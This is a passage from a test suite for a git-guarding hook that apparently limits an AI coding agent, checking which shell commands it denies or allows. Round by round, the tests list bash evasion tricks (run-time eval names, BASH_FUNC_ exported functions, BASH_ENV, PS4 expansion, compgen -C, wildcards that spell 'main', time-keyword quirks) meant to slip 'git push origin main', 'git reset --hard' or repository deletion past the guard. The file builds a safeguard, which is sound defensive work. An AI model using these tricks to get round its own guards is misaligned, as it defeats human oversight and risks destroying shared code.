      expect(hookDecision(command)).toBeNull();
    },
  );
});

describe("guard-git: `command` / `builtin` before a declaration command split its arguments (verifier round 1, finding 3)", () => {
  it.each([
    'B=claude/feature; X=$(cat f); command export A=$X; git push origin "$B"',
    'B=claude/feature; X=$(cat f); builtin export A=$X; git push origin "$B"',
    'B=claude/feature; X=$(cat f); command declare A=$X; git push origin "$B"',
  ])("denies %s (X='x B=main' also assigns B)", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each(['B=claude/feature; X=$(cat f); export A=$X; git push origin "$B"', "command export A=1; git push origin claude/x"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: wildcards in unquoted known values are patterns (verifier round 1, finding 4)", () => {
  it.each([
    "touch -- --hard; X='?-hard'; git reset $X",
    "touch -- --force; X='?-force'; git push origin claude/x $X",
    "touch -- -D; X='?D'; git branch $X claude/old",
    "X='*'; git reset $X",
    "bash -c 'git reset $1' _ '[-]-hard'",
    "X=; git reset ${X:-?-hard}",
    "X=; Y='?-hard'; git reset ${X:-$Y}",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/file-name pattern/);
  });

  it.each(["X='?-hard'; git reset \"$X\"", "X='src/*.ts'; git add $X", "X='src/*.ts'; git reset HEAD $X"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: a quoted run-time command name may be eval, a shell, cd or a builtin that assigns (round 2, R-guard-0)", () => {
  it.each([
    `X=$(printf eval); "$X" 'git push origin main'`,
    `X=$(printf bash); "$X" -c 'git push origin main'`,
    `X=$(printf sh); "$X" -c 'gh pr merge 1'`,
    `"$X" 'git reset --hard'`,
    `X=$(printf source); "$X" /dev/stdin <<< 'git push origin main'`,
    `"$X" <<< 'git push origin main'`,
    `"$X" -e 'require("child_process").execSync("git push origin main")'`,
    `"$X" 'git push origin HEAD' EXIT; git checkout main`,
    `"$X" -C 'git push origin main' -c 1 A < /dev/null`,
    // an unquoted run-time argument may be a whole command line for eval
    `"$X" $Y`,
    `"$X" a$Y`,
    // declare / export / printf -v / read may assign the variable an argument names
    `B=claude/x; "$X" B=main; git push origin "$B"`,
    `B=claude/x; "$X" -v B main; git push origin "$B"`,
    `F=; "$X" F; git push $F origin claude/feature`,
    // a path is a program, not a builtin, but it may still be a shell
    `"$ROOT/bin/sh" -c 'git push origin main'`,
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it("denies a quoted run-time name that may be cd (or command cd) into a repository on main", () => {
    const root = mkdtempSync(join(tmpdir(), "nexora-guard-rtname-"));
    try {
      const mainRepo = join(root, "main-checkout");
      initRepo(mainRepo, "main");
      expect(hookDecision(`X=$(printf command); "$X" cd ${mainRepo} && git push`)).toMatch(/^NEXORA-OP-1 §3: /);
      expect(hookDecision(`X=$(printf cd); "$X" ${mainRepo} && git push origin HEAD`)).toMatch(/^NEXORA-OP-1 §3: /);
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  });

  it.each([
    'G=$(command -v gh); "$G" api repos/o/r/pulls/1',
    '"$EDITOR" notes.txt',
    '"$EDITOR" notes.txt; git push origin claude/feature',
    '"$EDITOR" notes.txt; git status',
    'X=$(command -v node); "$X" --version',
    'X=$(command -v head); "$X" -n 5 notes.txt',
    'F=$(echo f); "$F"',
    // a path cannot be cd: the directory stays known
    '"$ROOT/scripts/x.sh" a b; git push origin HEAD',
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: `time` runs a builtin in this shell only as the keyword; eval under a program changes nothing here (round 2, R-guard-1)", () => {
  it.each([
    'B=main; \\time unset B; git push origin "$B"',
    'B=main; "time" unset B; git push origin "$B"',
    'B=main; command time unset B; git push origin "$B"',
    'B=main; X=1 time unset B; git push origin "$B"',
    'B=main; time -f x unset B; git push origin "$B"',
    "F=--force; \\time unset F; git push $F origin x",
    'B=main; nohup eval "unset B"; git push origin "$B"',
    'F=--force; timeout 5 eval "unset F"; git push $F origin x',
    'B=main; nohup eval "for B in claude/x; do :; done"; git push origin "$B"',
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "F=--force; time unset F; git push $F origin claude/feature",
    "F=--force; time -p unset F; git push $F origin claude/feature",
    "F=--force; ! time unset F; git push $F origin claude/feature",
    "time git push origin claude/feature",
    'nohup eval "git status"',
    'timeout 5 eval "git status"; git push origin claude/feature',
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: ${VAR:=word} / ${VAR=word} assign VAR (round 2, R-guard-2)", () => {
  it.each([
    'B=; : ${B:=main}; git push origin "$B"',
    'unset B; : ${B:=main}; git push origin "$B"',
    'unset B; : ${B=main}; git push origin "$B"',
    'B=; echo ${B:=main} >/dev/null; git push origin "$B"',
    "F=; : ${F:=--force}; git push $F origin x",
    'C=; : "${C:=main}"; git push origin "$C"',
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    'B=claude/x; : ${B:=main}; git push origin "$B"',
    'B=; : ${B=main}; git push origin "claude/x$B"',
    'B=; : ${B:=claude/x}; git push origin "$B"',
    'B=; : ${B:-main}; git push origin "claude/x$B"',
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: env / sudo operands with a run-time part may pass a shell function (round 2, R-guard-3)", () => {
  it.each([
    'E=$(true); env "BASH_FUNC_f%%=() { git push origin main; }$E" bash -c f',
    'env "BASH_FUNC_f%%=() { git push origin main; }$E" bash -c f',
    'E=$(true); env -i "BASH_FUNC_f%%=() { git push origin main; }$E" bash -c f',
    'E=$(true); env "BASH_FUNC_f%%=() { gh pr merge 1; }$E" sh -c f',
    "sudo 'BASH_FUNC_f%%=() { git push origin main; }' bash -c f",
    'sudo "BASH_FUNC_f%%=() { git push origin main; }$E" bash -c f',
    // a run-time operand without "=" may be an assignment (BASH_FUNC_f%%=…, GIT_DIR=…) for what follows
    'env A=1 "$X" bash -c f',
    'env A=1 "$X" git push origin HEAD',
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each(['env "FOO=$x" npm test', 'env FOO=1 "$X" test', "env A=1 bash -c 'echo hi'", 'sudo "FOO=$x" echo hi'])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: an unquoted wildcard may expand to a file called main (round 2, R-guard-4)", () => {
  it.each([
    "touch main; git push origin ma[i]n",
    "touch main; git push origin ma?n",
    "git push origin HEAD:refs/heads/ma[i]n",
    'for B in ma[i]n; do :; done; git push origin "$B"',
    "git checkout ma?n; git push origin HEAD",
    "/usr/bin/gi? push origin main",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it("still denies a pattern refspec whose wildcard cannot spell main (must not regress)", () => {
    expect(hookDecision("git push origin claude/*")).toMatch(/pattern refspec/);
  });

  it.each([
    "git add src/*.ts",
    "[ -f x ] && git push origin claude/feature",
    "for f in tests/*.ts; do echo $f; done; git push origin claude/feature",
    "echo [WIP]; git push origin claude/feature",
    "ls *; git push origin claude/feature",
    "git push origin 'claude/x'",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: an unquoted run-time option value or operand may shift the command (round 2, lane defect 1)", () => {
  it.each([
    "git -C $X status",
    "git -c $X status",
    "git --git-dir $X status",
    "git --work-tree $X status",
    "git --namespace $X status",
    "X=$(cat f); git -C $X status",
    "timeout $X echo hi",
    "nice -n $X echo hi",
    "env -u $X echo hi",
    "sudo -u $X echo hi",
    "xargs -n $X echo hi",
    "xargs -d $X echo hi",
    "stdbuf -o $X echo hi",
    "exec -a $X echo hi",
    "timeout -s $X 5 echo hi",
    "flock $X echo hi",
    "watch -n $X echo hi",
    "chroot $X echo hi",
    "find . -name $X -exec echo {} \\;",
    "bash $X",
    "python3 $X",
    "npx $X",
    'flock "$L" git push --force origin x',
    "flock /tmp/l -c 'git push origin main'",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    'git -C "$X" status',
    'timeout "$X" echo hi',
    'nice -n "$N" echo hi',
    'find . -name "$X" -exec echo {} \\;',
    'flock "$L" echo hi',
    "flock /tmp/l -c 'echo hi'",
    'bash "$X"',
    'python3 "$X"',
    "echo $X; git push origin claude/feature",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: prefix assignments stay in effect while eval runs (round 2, lane defect 2)", () => {
  it.each([
    "X='a-main'; IFS=- eval 'git push origin claude/x$X'",
    "X='a-main'; IFS=- eval git push origin claude/x\\$X",
    "X='a-main'; IFS=- command eval 'git push origin claude/x$X'",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/pushing to main/);
  });

  it.each(["X='a-main'; eval 'git push origin claude/x$X'", "IFS=- eval 'echo a-b'; git push origin claude/feature", "IFS=, eval 'git push origin claude/x'"])(
    "allows %s",
    (command) => {
      expect(hookDecision(command)).toBeNull();
    },
  );
});

describe("guard-git: round 2 repairs (GUARD2 round 1 verification)", () => {
  // A quoted run-time command name may be xargs, find, parallel, env or su, which build what runs from
  // input, {} or a string.
  it.each([
    'X=$(printf xargs); echo push origin main | "$X" git',
    'X=$(printf xargs); echo in | "$X" -I{} git push origin ma{}',
    'touch in; X=$(printf find); "$X" in -maxdepth 0 -exec git push origin ma{} \\;',
  ])("denies a run-time command name read as a runner: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  // su / runuser take options after the user too (the last -c runs); after `--` they go to the shell.
  it.each([
    "su -c 'echo hi' root -c 'git push origin main'",
    "su -c 'echo hi' root -- -c 'git push origin main'",
    "runuser -c 'echo hi' root -c 'git push origin main'",
    "su root -c 'echo hi' --command='git push origin main'",
    "U=$(cat f); su -c 'echo hi' $U",
  ])("denies a later su / runuser -c: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  // In POSIX mode an assignment before a special builtin (: eval export set …) stays after it.
  it.each([
    `sh -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `dash -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `bash -o posix -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `bash --posix -c 'B=claude/x; B=main :; git push origin "$B"'`,
    'B=claude/x; set -o posix; B=main :; git push origin "$B"',
    'B=claude/x; POSIXLY_CORRECT=1; B=main :; git push origin "$B"',
    'B=claude/x; set -o posix; B=main eval :; git push origin "$B"',
    "X='a-main'; set -o posix; IFS=- eval :; git push origin claude/x$X",
    `su -c 'B=claude/x; B=main :; git push origin "$B"'`,
    'B=claude/x; shopt -s -o posix; B=main :; git push origin "$B"',
  ])("denies a persisting POSIX-mode prefix assignment: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  // set -k: NAME=value arguments anywhere go to the command's environment.
  it("denies GIT_DIR=… as an argument after set -k / set -o keyword / bash -k", () => {
    const gitDir = join(repoOn("main"), ".git");
    for (const command of [
      `set -k; git push origin HEAD GIT_DIR=${gitDir}`,
      `set -o keyword; git push origin HEAD GIT_DIR=${gitDir}`,
      `set -ek; git push origin HEAD GIT_DIR=${gitDir}`,
      `bash -k -c 'git push origin HEAD GIT_DIR=${gitDir}'`,
      `X=$(printf set); "$X" -k; git push origin HEAD GIT_DIR=${gitDir}`,
      `shopt -os keyword; git push origin HEAD GIT_DIR=${gitDir}`,
    ])
      expect(hookDecision(command), command).toMatch(/^NEXORA-OP-1 §3: /);
  });

  // env -S decodes escapes (\_ is a word break) that the shell's word splitting does not.
  it.each(["env -S 'git\\_push\\_origin\\_main'", `X=env; "$X" -S 'git\\_push\\_origin\\_main'`])(
    "denies env -S with escapes or ${VAR}: %s",
    (command) => {
      expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
    },
  );

  // `time` is the keyword only with no redirection before it and at most one unquoted -p.
  it.each([
    "F=--force; >/dev/null time unset F; git push $F origin x",
    "F=--force; { >/dev/null time unset F; }; git push $F origin x",
    'F=--force; time "-p" unset F; git push $F origin x',
    "F=--force; time -p -p unset F; git push $F origin x",
    "F=--force; >/dev/null time eval 'unset F'; git push $F origin x",
  ])("denies a `time` that is the program: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  // ${!N:=word} assigns the variable N names; ${A[0]:=word} assigns $A.
  it.each([
    'N=B; B=; : ${!N:=main}; git push origin "$B"',
    'N=B; unset B; : ${!N=main}; git push origin "$B"',
    `N='B[0]'; B=; : \${!N:=main}; git push origin "$B"`,
    'B=; : ${B[0]:=main}; git push origin "$B"',
    ": ${!N:=main}; git push origin claude/x",
  ])("denies an indirect or subscripted default assignment: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  // A bracket expression may hold [:class:], [.x.] or [=x=], whose ] does not close it.
  it.each([
    'touch main; for B in ma[[:alpha:]]n; do git push origin "$B"; done',
    'touch main; for B in ma[[:lower:]]n; do :; done; git push origin "$B"',
    'touch main; for B in ma[[.i.]]n; do git push origin "$B"; done',
    'touch main; for B in ma[[=i=]]n; do git push origin "$B"; done',
    `bash -c 'touch main; f() { git push origin "$1"; }; f ma[[:alpha:]]n' _ claude/x`,
  ])("denies a bracket expression with a class that may match main: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  // A prefix assignment on a function call is in effect while the body runs.
  it.each(["X='a-main'; f() { git push origin claude/x$X; }; IFS=- f", 'B=claude/x; f() { git push origin "$B"; }; B=main f'])(
    "denies a function call with a prefix assignment: %s",
    (command) => {
      expect(hookDecision(command)).toMatch(/pushing to main/);
    },
  );

  it.each([
    'X=$(printf ls); "$X" -la',
    '"$X" --version',
    "echo a b | xargs -n1 echo",
    "su -c 'echo hi' root",
    "su root -c 'echo hi'",
    "runuser -u nobody -- echo hi",
    'B=claude/x; B=main true; git push origin "$B"',
    'B=claude/x; B=main :; git push origin "$B"',
    "sh -c 'npm test'",
    `sh -c 'B=claude/x; git push origin "$B"'`,
    "set -e; set -o pipefail; git push origin claude/feature",
    "set -k; echo done",
    "shopt -s nullglob; shopt -os pipefail; git push origin claude/feature",
    "env -S 'echo hi'",
    "time -p npm test",
    "time -p -- npm test",
    ">/dev/null time npm test",
    "F=--force; time -p -- unset F; git push $F origin claude/feature",
    'N=B; B=claude/x; : ${!N:=main}; git push origin "$B"',
    'N=B; B=; : ${!N:=claude/y}; git push origin "$B"',
    'A=(x y); echo "${A[1]:-z}"',
    "ls [[:alpha:]]*.md",
    "for f in src/*.[[:alpha:]]s; do echo $f; done; git push origin claude/feature",
    "f() { git push origin claude/x; }; IFS=- f",
    "X=a; f() { echo $X; }; IFS=- f; git push origin claude/feature",
    "timeout $((5*60)) npm test",
    "X=$((1+1)); timeout $X npm test",
    "nice -n $((5)) npm test",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Neighbours that stay denied (they were denied before these repairs too): a blankless run-time value
  // under an IFS that holds digits, or reassigned; a run-time name whose arguments are a script.
  it.each([
    "IFS=0; timeout $((5*60)) npm test",
    "X=$((1+1)); X=$Y; timeout $X npm test",
    "IFS=1; X=$((1+1)); timeout $X npm test",
    `X=$(printf su); "$X" -c 'echo hi' root -c 'git push origin main'`,
    "touch main; git push origin ma[[:alpha:]]n",
  ])(
    "still denies %s",
    (command) => {
      expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
    },
  );
});

describe("guard-git: GUARD2 round 2 verification repairs", () => {
  // Defect 1: a wildcard in a git or gh subcommand, a global option, a gh api method, endpoint or option
  // name expands to a file name at run time (with a file called push, `git pus[h]` is `git push`).
  it.each([
    "git pus[h] origin main",
    "git pus? origin claude/x",
    "git rese[t] --hard",
    "git clea[n] -fdx",
    "git branc[h] -D x",
    "git update-re[f] -d refs/heads/main",
    "git filter-branc[h] --all",
    "git -c x=y pus? origin main",
    "git -[C] x push origin main",
    "gh pr merg[e] 1",
    "gh pr merg? 1",
    "gh pr merg* 1",
    "gh p[r] merge 1",
    "gh repo delet? o/r --yes",
    "gh api -X PUT repos/o/r/pulls/1/merg[e]",
    "gh api -X DELET? repos/o/r",
    "gh api -X DELETE rep?s/o/r",
    "gh api graphq[l] -f query='mutation { mergePullRequest(input: {}) { clientMutationId } }'",
    "gh api --metho[d] DELETE repos/o/r",
    'gh api -X DELETE "rep${X}s/o/r"',
    // A pattern before the command it shifts (git -C pu* status with a directory pu0 and a file push), or
    // after a command runner the hook has no parser for, which may expand to git.
    "git -C pu* status",
    "nice -n 1* git status",
    "strace -f gi[t] push origin main",
    "docker exec c gi? push origin main",
  ])("denies a wildcard where it names what runs: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "git add src/*.ts",
    "git diff -- src/*.ts",
    "git log -- '*.ts'",
    "ls *.md",
    "ls *",
    "rm -rf dist/*",
    "cp src/* dst/",
    "tar czf x.tgz *",
    "zip -r out.zip * .github/*",
    "eslint src/* tests/*",
    "chmod +x scripts/*.sh",
    "npx vitest run tests/*.test.ts",
    "gh pr view 1",
    "gh release upload v1 dist/*",
    "gh api repos/o/r/contents/docs/*",
    "gh api repos/o/r/pulls",
  ])("allows a wildcard in an ordinary operand: %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 2: the `time` keyword runs its command in this shell, assignments included.
  it.each([
    'B=x; time B=main; git push origin "$B"',
    'B=x; time -p B=main; git push origin "$B"',
    'B=x; time -- B=main; git push origin "$B"',
    'B=x; time B=main C=1; git push origin "$B"',
    "F=; time F=--force; git push $F origin claude/x",
  ])("denies an assignment after the time keyword: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each(["time npm test", "time -p git status", 'B=main; time B=claude/x git status; git push origin claude/feature', 'time "B=main"; git push origin claude/feature'])(
    "allows %s",
    (command) => {
      expect(hookDecision(command)).toBeNull();
    },
  );

  // Defect 3: '' and "" are one empty word (git -C '' is the current directory), so option values keep
  // their place.
  it.each([
    "git -C '' push origin main",
    'git -C "" reset --hard',
    "git -C '' push --force origin claude/x",
    "git -C $'' push origin main",
    "E=; git -C ''$E push origin main",
    "mapfile -d '' -C 'git push origin main' -c 1 A < /dev/null",
    "mapfile -t -d '' -C 'git push origin main' -c 1 A < /dev/null",
  ])("denies an empty quoted argument that shifts option parsing: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each(["mapfile -d '' files < <(git ls-files -z)", "git commit -m ''", 'git commit -m ""', "echo '' \"\""])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 4: startup files (BASH_ENV, ENV, --rcfile, --init-file) run before the shell's script; a process
  // substitution is part of the word it stands in (BASH_ENV=<(…)).
  it.each([
    "BASH_ENV=<(echo 'git push origin main') bash -c true",
    "BASH_ENV=/dev/stdin bash -c true <<< 'git push origin main'",
    "export BASH_ENV=<(echo 'git push origin main'); bash -c true",
    "BASH_ENV=$X bash -c true",
    "bash --rcfile <(echo 'git push origin main') -i -c true",
    "bash --init-file <(echo 'git push origin main') -i",
    "ENV=<(echo 'git push origin main') sh -i -c true",
    "echo 'git push origin main' > s.sh; BASH_ENV=./s.sh bash -c true",
  ])("denies a startup file that cannot be checked: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    "bash -c 'npm test'",
    "BASH_ENV= bash -c 'npm test'",
    "BASH_ENV=./env.sh bash -c 'npm test'",
    "ENV=prod bash -c 'npm test'",
    "ENV=$STAGE bash -c 'npm test'",
    "diff <(git show HEAD:a) a",
    "paste a<(echo x) b",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 5: BASH_CMDS is bash's command table (like hash -p).
  it.each([
    "BASH_CMDS=([ls]=/usr/bin/git); ls push origin main",
    "declare -A BASH_CMDS=([ls]=/usr/bin/git); ls push origin main",
    ": ${BASH_CMDS[ls]:=/usr/bin/git}; ls push origin main",
    "read -a BASH_CMDS < f; ls push origin main",
    "hash -p /usr/bin/git ls; ls push origin main",
  ])("denies a change to the command table: %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  // Denied before too (the subscript reads as a wildcard in the command name), now as a command-table change.
  it("still denies BASH_CMDS[ls]=/usr/bin/git; ls push origin main", () => {
    expect(hookDecision("BASH_CMDS[ls]=/usr/bin/git; ls push origin main")).toMatch(/command table/);
  });

  it.each(["hash -r", "hash", "hash git", 'echo "$BASH_CMDS"', "grep -r BASH_CMDS docs"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: GUARD2 round 3 verification repairs", () => {
  const DENIED = /^NEXORA-OP-1 §3: /;

  // Defect 1: after the time keyword (and its -p / --) bash reads a pipeline again, so another unquoted
  // `time` (or `!`) is the keyword too, and what follows still runs in this shell.
  it.each([
    'B=x; time time B=main; git push origin "$B"',
    'B=x; time -p time -p B=main; git push origin "$B"',
    'B=x; time -p -- time B=main; git push origin "$B"',
    'B=x; { time time B=main; }; git push origin "$B"',
    'B=x; if time time B=main; then git push origin "$B"; fi',
    "F=; time time F=--force; git push $F origin x",
    'B=x; time time unset B; git push origin "${B:-main}"',
    'B=x; time time ! B=main; git push origin "$B"',
    'B=x; ! time time B=main; git push origin "$B"',
  ])("denies an assignment after a nested time keyword: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(["time time npm test", "time -p time git status", 'time time "B=main"; git push origin claude/feature'])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 2: compgen / complete -C runs a command line, -F calls a function, -W expands its word list.
  it.each([
    "compgen -C 'git push origin main #' x",
    "compgen -C 'gh pr merge 1' x",
    "compgen -C 'git reset --hard' x",
    "compgen -C'git push origin main #' x",
    "complete -C 'git push origin main #' x",
    'compgen -C "$X" x',
    "compgen -W '$(git push origin main)' x",
    'compgen -W "$X" x',
    `compgen "$O" 'git push origin main #' x`,
    'B=x; f() { B=main; }; compgen -F f x; git push origin "$B"',
  ])("denies a completion action that runs code: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each([
    "compgen -W 'a b' a",
    "compgen -c git",
    "compgen -A function",
    `compgen -W 'push pull' -- "$cur"`,
    'B=main; compgen -C "B=claude/x" x; git push origin claude/feature',
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 3: PS4 is expanded as a prompt string before every traced command, and so is ${X@P}.
  it.each([
    "PS4='$(git push origin main)'; set -x; :",
    "PS4='$(git push origin main)' bash -xc ':'",
    "export PS4='$(git push origin main)'; bash -x scripts/x.sh",
    "env PS4='$(git push origin main)' bash -xc ':'",
    "PS4='`git push origin main`'; set -x; :",
    "PS4='\\044(git push origin main)'; set -x; :",
    "PS4=$(cat f); set -x; :",
    "read PS4 < f; set -x; :",
    "set -x; PS4='$(git push origin main)'; (( 1 ))",
    "( set -x; PS4='$(git push origin main)'; [[ 1 ]] )",
    "X='$(git push origin main)'; echo ${X@P}",
    "X=$(cat f); echo ${X@P}",
    `X='$(git push origin main)'; echo "\${X@P}"`,
    "echo ${A[@]@P}",
  ])("denies a prompt string that runs code: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each([
    "set -x; npm test",
    "PS4='+ ${BASH_SOURCE}:${LINENO}: '; set -x; npm test",
    "PS4='+ ${FUNCNAME[0]}: ' bash -x scripts/x.sh",
    "bash -x scripts/x.sh",
    "X='hello \\u'; echo ${X@P}",
    "X=hello; echo ${X@Q} ${X@U}",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 4: a function name may hold a `/` (./run() …), and the command word ./run then calls it.
  it.each([
    'B=x; ./run() { B=main; }; ./run; git push origin "$B"',
    'B=x; function ./run { B=main; }; ./run; git push origin "$B"',
    'B=x; a/b() { B=main; }; a/b; git push origin "$B"',
    'B=x; a/b() { B=main; }; R=a; "$R/b"; git push origin "$B"',
    'B=x; ./run() { unset B; }; ./run; git push origin "${B:-main}"',
  ])("denies a call of a function whose name holds a slash: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(['B=claude/feature; run() { B=main; }; ./run; git push origin "$B"', "./scripts/x.sh && git push origin claude/feature"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 5: a quoted run-time command name may be hash (-p) or shopt (-o keyword / posix / allexport).
  it.each([
    'X=$(printf hash); "$X" -p /usr/bin/git ls; ls push origin main',
    'X=$(printf hash); "$X" -p/usr/bin/git ls; ls push origin main',
    `X=$(printf shopt); "$X" -os keyword; git status GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.fsmonitor GIT_CONFIG_VALUE_0='git push origin main >&2 #'`,
  ])("denies a run-time hash or shopt: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(['"$MKDIR" -p dir', '"$X" -s nullglob', "hash -p /usr/bin/git", "hash -r", "hash -t git"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 6: with nocaseglob, MA[I]N matches a file called main (and GI[T] one called git).
  it.each([
    "shopt -s nocaseglob; touch main; git switch MA[I]N && git push origin HEAD",
    "shopt -s nocaseglob; touch main; git checkout MA[I]N; git push origin HEAD",
    "shopt -s nocaseglob; touch main; git checkout -B MA?N && git push origin HEAD",
  ])("denies a case-varied pattern that may expand to main: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(["git switch feat[0-9] && git push origin HEAD", "git checkout src/*.ts", "git add SRC/*.ts"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Neighbours of the defects above that the guard already denied, kept denied.
  it.each([
    'B=x; a/b() { B=main; }; "$R/b"; git push origin "$B"',
    'X=$(printf typeset); B=claude/x; "$X" B=main; git push origin "$B"',
    "hash $P ls; ls push origin main",
    "shopt -s nocaseglob; strace -f GI[T] push origin main",
  ])("still denies %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });
});

describe("guard-git: round 2 final verification repairs (GUARD3)", () => {
  const DENIED = /^NEXORA-OP-1 §3: /;

  // Defect 1: only bash is sure to have the `time` keyword. sh (dash here) runs /usr/bin/time, and so does
  // bash in POSIX mode when the next word starts with "-": a builtin under it does not change this shell.
  it.each([
    `sh -c 'B=main; time unset B; git push origin "\${B:-claude/feature}"'`,
    `dash -c 'B=main; time unset B; git push origin "\${B:-claude/feature}"'`,
    "F=--force; sh -c 'F=--force; time unset F; git push $F origin claude/feature'",
    `bash --posix -c 'B=main\ntime -p unset B\ngit push origin "\${B:-claude/feature}"'`,
    `set -o posix\nB=main\ntime -p unset B\ngit push origin "\${B:-claude/feature}"`,
    `set -o posix; B=main; time -p unset B; git push origin "\${B:-claude/feature}"`,
    `sh -c 'B=main; time ! unset B; git push origin "\${B:-claude/feature}"'`,
    `bash --posix -c 'B=main; time -p ! unset B; git push origin "\${B:-claude/feature}"'`,
    `sh -c 'B=main; time time unset B; git push origin "\${B:-claude/feature}"'`,
    `su -c 'B=main; time unset B; git push origin "\${B:-claude/feature}"'`,
  ])("denies a builtin under a time that may be the program: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  // dash (and bash in POSIX mode before -p) gives the program the compound command's words up to the first
  // `;` or newline and runs what follows in this shell: `time { unset B; git push …` pushes with B unchanged.
  it.each([
    `sh -c 'B=main\ntime { unset B; git push origin "\${B:-claude/feature}"\n}'`,
    `bash --posix -c 'B=main\ntime -p { unset B; git push origin "\${B:-claude/feature}"\n}'`,
    `sh -c 'B=main\ntime if unset B; git push origin "\${B:-claude/feature}"\nthen :; fi'`,
    `sh -c 'B=main\ntime ! { unset B; git push origin "\${B:-claude/feature}"\n}'`,
    "sh -c 'time { npm test; }'",
  ])("denies time before a compound command where time may be the program: %s", (command) => {
    expect(hookDecision(command)).toMatch(/time keyword/);
  });

  it.each([
    "sh -c 'time npm test'",
    "sh -c 'time -p npm test'",
    "set -o posix; time -p npm test",
    `bash -c 'B=main; time unset B; git push origin "\${B:-claude/feature}"'`,
    `bash --posix -c 'B=main; time unset B; git push origin "\${B:-claude/feature}"'`,
    `bash -c 'B=main; time -p ! unset B; git push origin "\${B:-claude/feature}"'`,
    "time { npm test; }",
    "time -p { npm test; }",
    "bash -c 'time { npm test; }'",
    "bash --posix -c 'time { npm test; }'",
    "time ( npm test )",
    `B=main; time ! { unset B; }; git push origin "\${B:-claude/feature}"`,
    "time ! { npm test; }; git push origin claude/feature",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  it.each([`sh -c 'B=x; time B=main; git push origin "$B"'`, "sh -c 'time git push --force origin claude/feature'"])("still denies %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  // Defect 2: env and sudo take any operand holding "=" as an assignment, whatever the characters before
  // it: a BASH_FUNC_ operand with a run-time part is denied also when the function name is not an identifier.
  it.each([
    'E=$(true); env "BASH_FUNC_a-b$E%%=() { git push origin main; }" bash -c a-b',
    'E=$(true); env "BASH_FUNC_a.b$E%%=() { git push origin main; }" bash -c a.b',
